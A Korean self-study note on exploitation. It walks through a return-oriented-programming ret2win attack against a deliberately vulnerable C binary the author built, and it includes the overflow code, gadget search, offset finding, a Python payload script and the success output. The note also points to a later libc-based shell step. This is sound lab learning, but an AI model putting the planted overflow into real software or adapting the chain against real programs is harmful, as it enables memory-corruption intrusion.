# ROP — NX 우회 ret2win (실습 노트)

> 시스템 해킹 공부 3일차 — Day 4에서 배운 **NX(스택 실행 금지)** 를 **ROP(Return Oriented Programming)** 로 우회.
> 직접 만든 취약 바이너리에서 가젯 체인으로 미호출 함수 `win(0xdeadbeef)` 실행 성공.
> 환경: WSL Ubuntu / gcc / gdb(pwndbg) / ROPgadget

## 0. ROP란?

NX가 켜지면 스택에 넣은 코드는 실행 불가 → 셸코드 주입 공격 차단.
해법: 새 코드 대신 **프로그램에 이미 있는 코드 조각(gadget)을 `ret`으로 이어붙여** 공격.

- 가젯은 `ret`으로 끝남 → `ret`이 스택에서 다음 가젯 주소를 pop → 체인이 이어짐
- 스택은 한 칸씩 순서대로 소비됨 → 쓸 값을 순서대로 배치

## 1. 대상 바이너리

```c
void win(long key) {
    if (key == 0xdeadbeef) { write(1, "\n[+] ROP SUCCESS!\n", 18); _exit(0); }
    write(1, "\n[-] wrong key\n", 15);
}
void gadget() { asm volatile ("pop %rdi; ret"); }  // 학습용 가젯
void vuln() { char buf[16]; write(1,"input> ",7); read(0, buf, 200); }  // 오버플로우
int main() { vuln(); return 0; }
```
```bash
gcc -o rop1 rop1.c -fno-stack-protector -no-pie
```

## 2. 목표 & 체인 원리

`win`을 `key==0xdeadbeef`로 호출. x64 호출규약상 **첫 인자 = rdi** → `pop rdi; ret` 가젯으로 rdi 세팅.

```
[패딩 × offset] [pop rdi; ret] [0xdeadbeef] [win 주소]
                     ↓
  pop rdi가 0xdeadbeef를 rdi에 넣고 → ret이 win으로 점프 → win(0xdeadbeef)
```

## 3. 가젯 & 보호기법 확인

checksec: **NX enabled**(ROP 필요), No canary, No PIE.
```bash
ROPgadget --binary rop1 | grep -E "pop rdi ; ret$"
# 0x4011d8 : pop rdi ; ret
```

![checksec gadget](./images/01_checksec_gadget.png)

> 최신 glibc는 CET로 깨끗한 가젯이 드물어 학습용 가젯을 직접 심음.

## 4. offset (cyclic)

```
cyclic 50 → run → 패턴 입력 → crash → cyclic -l
```

![cyclic crash](./images/02_cyclic_crash.png)
![offset win](./images/03_offset_win.png)

```
offset = 24   (buf[16] + saved rbp[8])
win    = 0x401176
pop_rdi= 0x4011d8
```

## 5. 익스플로잇

```python
import sys, struct
offset  = 24
pop_rdi = 0x4011d8
win     = 0x401176

payload  = b'A' * offset
payload += struct.pack('<Q', pop_rdi)
payload += struct.pack('<Q', 0xdeadbeef)
payload += struct.pack('<Q', win)
sys.stdout.buffer.write(payload)
```

![exploit code](./images/04_exploit_code.png)

```bash
python3 exploit.py > payload
./rop1 < payload
```

## 6. 결과

![success](./images/05_success.png)

```
input> 
[+] ROP SUCCESS!
```

NX가 켜진 바이너리에서 가젯 체인으로 미호출 함수 실행 = **ROP로 NX 우회 성공.**

## 정리 (기법)

| 요소 | 내용 |
|---|---|
| 우회 대상 | NX (스택 실행 금지) |
| 핵심 | `ret`으로 끝나는 gadget 체이닝 |
| 인자 제어 | `pop rdi ; ret` → rdi (첫 인자) |
| 재료 | offset(cyclic) + 가젯 주소 + 대상 함수 주소 |

## 다음 단계

- libc 가젯 + libc leak → `system("/bin/sh")` 셸 획득
